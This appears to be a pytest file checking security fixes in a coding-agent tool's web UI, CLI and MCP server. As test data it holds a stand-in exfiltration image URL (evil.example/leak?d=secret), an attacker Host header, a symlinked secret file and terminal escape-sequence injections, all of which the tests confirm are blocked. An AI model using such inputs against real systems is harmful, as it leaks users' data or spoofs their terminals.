"""Interfaces: fixes from the review (web hardening, git changes, steering, CLI output)."""

from __future__ import annotations

import asyncio
import io
import json
import shutil
import socket
import subprocess
import time
from pathlib import Path

import httpx
import pytest
from fastapi.testclient import TestClient
from mcp.shared.memory import create_connected_server_and_client_session

from toolloom.config import Config
from toolloom.core.session import SessionBusy, SessionStore
from toolloom.interfaces import cli as cli_module
from toolloom.interfaces.cli import CLI
from toolloom.interfaces.mcp_agent import _hint, create_agent_server
from toolloom.interfaces.render import describe_call, full_call, preview, sanitize
from toolloom.interfaces.web import files
from toolloom.interfaces.web.server import allowed_hosts, create_app
from toolloom.llm.fake import call
from toolloom.llm.types import ToolCall

from .conftest import can_symlink

STATIC = Path(__file__).resolve().parents[1] / "toolloom" / "interfaces" / "web" / "static"
LOCAL = "http://localhost"


def _events(client, sid):
    with client.stream("GET", f"/api/sessions/{sid}/stream") as r:
        lines = [line for line in r.iter_lines() if line.startswith("data: ")]
    return [json.loads(line[6:]) for line in lines]


# -- web: CSP, Host allow-list, models, run buffers ------------------------------------


def test_index_sends_a_csp_and_has_no_inline_script(make_runtime):
    with TestClient(create_app(runtime=make_runtime()), base_url=LOCAL) as client:
        r = client.get("/")
        csp = r.headers["content-security-policy"]
        assert "default-src 'self'" in csp and "img-src 'self' data: blob:" in csp
        assert "frame-ancestors 'none'" in csp and "object-src 'none'" in csp
        # CSP without 'unsafe-inline' scripts: every script must be a file
        assert "<script>" not in r.text and "/static/js/theme.js" in r.text
        assert client.get("/static/js/theme.js").status_code == 200


def test_host_header_is_always_checked(make_runtime, tmp_path):
    rt = make_runtime()
    with TestClient(create_app(runtime=rt)) as client:  # TestClient's Host: testserver
        assert client.get("/api/config").status_code == 403
        for host in ("localhost:8000", "127.0.0.1", "[::1]:9"):
            assert client.get("/api/config", headers={"Host": host}).status_code == 200

    # Bound to every interface: no longer "anything goes" (DNS rebinding).
    rt = make_runtime(config=Config(home=tmp_path / "h2", host="0.0.0.0"))
    with TestClient(create_app(runtime=rt)) as client:
        assert client.get("/api/config", headers={"Host": "attacker.example"}).status_code == 403
        me = socket.gethostname()
        assert client.get("/api/config", headers={"Host": f"{me}:8000"}).status_code == 200

    cfg = Config(home=tmp_path / "h3", host="192.168.1.5")
    assert "192.168.1.5" in allowed_hosts(cfg) and "testserver" not in allowed_hosts(cfg)
    cfg.allowed_hosts = ["Toolloom.LAN", "fe80::1"]  # optional config list
    assert {"toolloom.lan", "[fe80::1]"} <= allowed_hosts(cfg)


def test_models_endpoint_returns_qualified_ids(make_runtime):
    with TestClient(create_app(runtime=make_runtime()), base_url=LOCAL) as client:
        assert [m["id"] for m in client.get("/api/models").json()] == ["fake:fake"]


def test_finished_run_buffer_is_dropped(make_runtime, workspace):
    rt = make_runtime(["one", "two"])
    app = create_app(runtime=rt)
    web = app.state.web
    with TestClient(app, base_url=LOCAL) as client:
        sid = client.post("/api/sessions", json={"workspace": str(workspace)}).json()["id"]
        client.post(f"/api/sessions/{sid}/messages", json={"text": "a"})
        first = web.runs[sid]
        _events(client, sid)
        assert web.runs[sid] is first  # kept for a while: a late viewer can still replay

        client.post(f"/api/sessions/{sid}/messages", json={"text": "b"})
        assert web.runs[sid] is not first  # a newer run replaces the old buffer
        web.keep_finished = 0
        assert _events(client, sid)[-1]["type"] == "done"
        for _ in range(100):
            if sid not in web.runs:
                break
            time.sleep(0.02)
        assert sid not in web.runs
        assert client.get(f"/api/sessions/{sid}").json()["last_seq"] == 0


def test_delete_refused_while_running_elsewhere(make_runtime, workspace, monkeypatch):
    rt = make_runtime()
    with TestClient(create_app(runtime=rt), base_url=LOCAL) as client:
        sid = client.post("/api/sessions", json={"workspace": str(workspace)}).json()["id"]

        def busy(session_id):
            raise SessionBusy(session_id)

        monkeypatch.setattr(rt.store, "delete", busy)
        assert client.delete(f"/api/sessions/{sid}").status_code == 409


async def test_steering_an_ending_run_starts_the_next_turn(make_runtime, workspace, monkeypatch):
    rt = make_runtime(["late reply"])
    app = create_app(runtime=rt)
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=app), base_url=LOCAL) as c:
        sid = (await c.post("/api/sessions", json={"workspace": str(workspace)})).json()["id"]
        live = rt.live[sid]
        gate = asyncio.Event()
        live.task = asyncio.create_task(gate.wait())  # a run past its last step
        monkeypatch.setattr(live.agent, "steer", lambda text, images=None: False)
        sending = asyncio.create_task(c.post(f"/api/sessions/{sid}/messages",
                                             json={"text": "late"}))
        await asyncio.sleep(0.1)
        assert not sending.done()  # waits for the old run to finish
        gate.set()
        assert (await sending).json() == {"started": True}
        await live.task
        assert [m.content for m in live.session.messages] == ["late", "late reply"]

        # An older core's steer() returns None: that means delivered.
        gate2 = asyncio.Event()
        live.task = asyncio.create_task(gate2.wait())
        monkeypatch.setattr(live.agent, "steer", lambda text, images=None: None)
        r = await c.post(f"/api/sessions/{sid}/messages", json={"text": "more"})
        assert r.json() == {"steered": True}
        gate2.set()
        await live.task
    await rt.aclose()


# -- web: JS behaviour (needs node) -------------------------------------------------------

_NODE_PRELUDE = """
import { createRequire } from "node:module";
import { pathToFileURL } from "node:url";
const [static_dir] = process.argv.slice(2);
const store = {};
globalThis.Element = class {}; globalThis.DocumentFragment = class {};
globalThis.document = { addEventListener() {} };
Object.defineProperty(globalThis, "navigator", { value: { platform: "test" }, configurable: true });
globalThis.localStorage = { getItem: (k) => store[k] ?? null, setItem: (k, v) => { store[k] = String(v); } };
globalThis.location = new URL("http://localhost:8000/");
globalThis.window = { markdownit: createRequire(import.meta.url)(static_dir + "/vendor/markdown-it.min.js") };
const load = (name) => import(pathToFileURL(static_dir + "/js/" + name).href);
"""


def _node(tmp_path: Path, body: str) -> str:
    node = shutil.which("node")
    if node is None:
        pytest.skip("node is not installed")
    script = tmp_path / "check.mjs"
    script.write_text(_NODE_PRELUDE + body, encoding="utf-8")
    out = subprocess.run([node, str(script), str(STATIC)], capture_output=True, text=True,
                         timeout=60, encoding="utf-8")
    assert out.returncode == 0, out.stderr
    return out.stdout


def test_markdown_only_loads_same_origin_images(tmp_path):
    out = json.loads(_node(tmp_path, """
const { markdownToHtml } = await load("markdown.js");
console.log(JSON.stringify({
  remote: markdownToHtml("![x](https://evil.example/leak?d=secret)"),
  relative: markdownToHtml("![chart](/api/sessions/s/raw?path=a.png)"),
  data: markdownToHtml("![d](data:image/png;base64,AAAA)"),
  protocol: markdownToHtml("![p](//evil.example/x.png)"),
}));
"""))
    assert "<img" not in out["remote"] and "evil.example" in out["remote"]
    assert "<img" not in out["protocol"]
    assert '<img src="/api/sessions/s/raw?path=a.png"' in out["relative"]
    assert "<img" in out["data"]


def test_models_js_qualifies_ids_and_migrates_prefs(tmp_path):
    out = json.loads(_node(tmp_path, """
const util = await load("util.js");
const m = await load("models.js");
m.setBackends([{ name: "cc", type: "commandcode", default: true }, { name: "bedrock", type: "bedrock", default: false }]);
util.prefs.set("defaultModel", "gpt-x");
util.prefs.set("recentModels", ["gpt-x", "bedrock:us.anthropic.y", "cc:gpt-x"]);
m.migrateModelPrefs();
console.log(JSON.stringify({
  q: [m.qualify("gpt-x"), m.qualify("bedrock:z"), m.qualify("cc:gpt-x")],
  same: m.sameModel("gpt-x", "cc:gpt-x"),
  short: m.shortName("cc:gpt-x"),
  dm: util.prefs.get("defaultModel"), recent: util.prefs.get("recentModels"),
}));
"""))
    assert out["q"] == ["cc:gpt-x", "bedrock:z", "cc:gpt-x"] and out["same"]
    assert out["short"] == "gpt-x"
    assert out["dm"] == "cc:gpt-x" and out["recent"] == ["cc:gpt-x", "bedrock:us.anthropic.y"]


# -- web: git changes ---------------------------------------------------------------------


def _run_git(cwd: Path, *args: str) -> None:
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", *args],
                   cwd=cwd, check=True, capture_output=True)


@pytest.mark.skipif(shutil.which("git") is None, reason="git is not installed")
def test_git_changes_in_a_repo_subfolder(tmp_path):
    repo = tmp_path / "repo"
    ws = repo / "sub"
    ws.mkdir(parents=True)
    _run_git(repo, "init", "-q")
    (repo / "top.txt").write_text("top\n")
    (ws / "tracked.txt").write_text("one\n")
    (ws / "old name.txt").write_text("moved\n")
    _run_git(repo, "add", ".")
    _run_git(repo, "commit", "-q", "-m", "init")
    _run_git(repo, "config", "diff.external", "no-such-diff-tool")  # must not be used

    (repo / "top.txt").write_text("top changed\n")  # outside the workspace
    (ws / "tracked.txt").write_text("two\n")
    _run_git(repo, "mv", "sub/old name.txt", "sub/new name.txt")
    (ws / "café ñ.txt").write_text("hola\n", encoding="utf-8")
    secret = tmp_path / "secret.txt"
    secret.write_text("TOP SECRET\n")
    if can_symlink(tmp_path):
        (ws / "link.txt").symlink_to(secret)

    out = files.git_changes(ws)
    by_path = {f["path"]: f for f in out["files"]}
    assert out["git"] and "top.txt" not in by_path and "../top.txt" not in by_path
    assert by_path["tracked.txt"]["status"] == "modified"
    assert "+two" in by_path["tracked.txt"]["diff"]  # git's own diff, not diff.external
    assert by_path["new name.txt"]["status"] == "renamed"
    assert by_path["café ñ.txt"]["status"] == "added"
    assert "+hola" in by_path["café ñ.txt"]["diff"]
    assert all("TOP SECRET" not in f["diff"] for f in out["files"])
    if "link.txt" in by_path:
        assert by_path["link.txt"]["diff"] == ""


def test_git_status_parser_handles_renames_and_odd_names():
    raw = b"R  new.txt\0old.txt\0 M a -> b.txt\0?? \"q\".txt\0"
    assert files._status_entries(raw) == [("R ", "new.txt"), (" M", "a -> b.txt"),
                                           ("??", '"q".txt')]


def test_git_changes_outside_a_repo(tmp_path):
    assert files.git_changes(tmp_path) == {"git": False, "files": []}


# -- CLI ----------------------------------------------------------------------------------


def test_sanitize_strips_terminal_controls():
    assert sanitize("a\x1b[2Jb\x9b31m\r\n\tc\x07\x7f") == "a[2Jb31m\n\tc"
    assert "\x1b" not in preview("ok\x1b]0;title\x07")
    assert "\x1b" not in describe_call("write", {"path": "x\x1b[1A.txt", "content": ""})
    assert "\x1b" not in describe_call("python", {"code": "print('\x1b[2J')"})
    assert "\x1b" not in describe_call("other", {"q": "\x1b[2J"})
    assert "\x1b" not in full_call("python", {"code": "a\x1b[2J\nb"})


async def test_cli_output_has_no_escape_sequences(make_runtime, workspace, capsys):
    rt = make_runtime(["hi\x1b]0;pwned\x07 there\x1b[2J"])
    cli = CLI(rt, workspace=workspace, model=None, confirm=False)
    try:
        await cli.open()
        await cli.turn("go")
        out = capsys.readouterr()
        assert "\x1b" not in out.out + out.err and "\x07" not in out.out
        assert "hi]0;pwned there[2J" in out.out
    finally:
        await rt.aclose()


async def test_cli_approval_shows_the_whole_call_and_python_defaults_to_no(
    make_runtime, workspace, capsys
):
    rt = make_runtime()
    answers = iter(["\n", "y\n", "\n", None])
    cli = CLI(rt, workspace=workspace, model=None, confirm=True, ask=lambda prompt: next(answers))
    try:
        code = ToolCall("c1", "python", {"code": "import os\nos.remove('x')\x1b[2K\nprint(3)"})
        assert not await cli.approve(code)  # Enter: no, for code
        out = capsys.readouterr().out
        assert "os.remove('x')" in out and "print(3)" in out and "\x1b" not in out
        assert await cli.approve(code)
        write = ToolCall("c2", "write", {"path": "a.txt", "content": "x"})
        assert await cli.approve(write)  # Enter: yes, for other tools
        assert not await cli.approve(write)  # EOF
    finally:
        await rt.aclose()


def test_cli_ask_reads_synchronously(monkeypatch, capsys):
    monkeypatch.setattr("sys.stdin", io.StringIO("y\n"))
    assert cli_module._ask("allow? ") == "y\n"
    assert cli_module._ask("allow? ") is None  # EOF
    assert "allow?" in capsys.readouterr().out


async def test_cli_ctrl_c_at_approval_stops_the_turn(make_runtime, workspace, capsys):
    rt = make_runtime([call("python", "p1", code="print(1)"), "never"])

    def interrupt(prompt):
        raise KeyboardInterrupt

    cli = CLI(rt, workspace=workspace, model=None, confirm=True, ask=interrupt)
    try:
        await cli.open()
        await cli.turn("run it")
        assert cli.failed and "[interrupted]" in capsys.readouterr().out
        tool = [m for m in cli.live.session.messages if m.role == "tool"]
        assert len(tool) == 1 and tool[0].is_error
        assert not cli.live.running
        cli.confirm = False
        assert await cli.turn("again") == "never"  # the CLI is still usable
    finally:
        await rt.aclose()


async def test_cli_resume_takes_the_sessions_model(make_runtime, workspace):
    rt = make_runtime()
    other = await rt.open(workspace=workspace, model="fake:second")
    await collect_run(other)
    sid = other.id
    await rt.close_session(sid)

    cli = CLI(rt, workspace=workspace, model="fake:first", confirm=False)
    try:
        await cli.open()
        assert cli.live.agent.model == "fake:first"
        await cli.command(f"/resume {sid}")
        assert rt.gateway.qualify(cli.live.agent.model) == "fake:second"
        assert cli.model == cli.live.agent.model  # the CLI's model follows the session
    finally:
        await rt.aclose()

    rt = make_runtime()
    cli = CLI(rt, workspace=workspace, model="fake:third", confirm=False)  # -m with -r
    try:
        await cli.open(sid)
        assert cli.live.agent.model == "fake:third"
    finally:
        await rt.aclose()


async def collect_run(live, text: str = "hi"):
    return [ev async for ev in live.run(text)]


# -- MCP agent server ---------------------------------------------------------------------


def test_bedrock_auth_hint_is_about_aws_credentials():
    hint = _hint({"code": "auth"}, "bedrock", "m", {"type": "bedrock"})
    assert "aws sso login" in hint and "AWS_PROFILE" in hint and "api_key" not in hint
    other = _hint({"code": "auth"}, "cc", "m", {"type": "commandcode"})
    assert "api_key" in other


def _sid(result) -> str:
    return result.structuredContent["session_id"]


async def test_delegate_resume_keeps_the_sessions_model(make_runtime, workspace):
    rt = make_runtime(["a", "b", "c"])
    server = create_agent_server(rt, workspace, model="fake:server-default")
    async with create_connected_server_and_client_session(server._mcp_server) as client:
        first = await client.call_tool("delegate", {"task": "x", "model_id": "fake:chosen"})
        sid = _sid(first)
        await rt.close_session(sid)  # cold: reopened from disk
        await client.call_tool("delegate", {"task": "y", "session_id": sid})
        assert rt.fake.requests[-1]["model"] == "chosen"
        await rt.close_session(sid)
        await client.call_tool("delegate", {"task": "z", "session_id": sid,
                                            "model_id": "fake:override"})
        assert rt.fake.requests[-1]["model"] == "override"
    await rt.aclose()


async def test_delegate_closes_a_session_busy_elsewhere(make_runtime, workspace):
    rt = make_runtime(["done"])
    server = create_agent_server(rt, workspace)
    async with create_connected_server_and_client_session(server._mcp_server) as client:
        sid = _sid(await client.call_tool("delegate", {"task": "first"}))
        await rt.close_session(sid)
        other = SessionStore(rt.config.sessions_dir).claim(sid)
        try:
            busy = await client.call_tool("delegate", {"task": "more", "session_id": sid})
            assert busy.isError
            assert sid not in rt.live  # not left open past MAX_LIVE
        finally:
            other.release()
    await rt.aclose()



def test_allowed_hosts_come_from_global_config_and_env_not_the_project(tmp_path, monkeypatch):
    import json as _json

    from toolloom.config import load_config

    home, ws = tmp_path / "home", tmp_path / "ws"
    (ws / ".toolloom").mkdir(parents=True)
    home.mkdir()
    monkeypatch.setenv("TOOLLOOM_HOME", str(home))
    (home / "config.json").write_text(_json.dumps({"allowed_hosts": ["box.lan"]}))
    (ws / ".toolloom" / "config.json").write_text(_json.dumps({"allowed_hosts": ["evil.example"]}))
    monkeypatch.setenv("TOOLLOOM_ALLOWED_HOSTS", "a.lan, b.lan")
    assert load_config(ws).allowed_hosts == ["box.lan", "a.lan", "b.lan"]
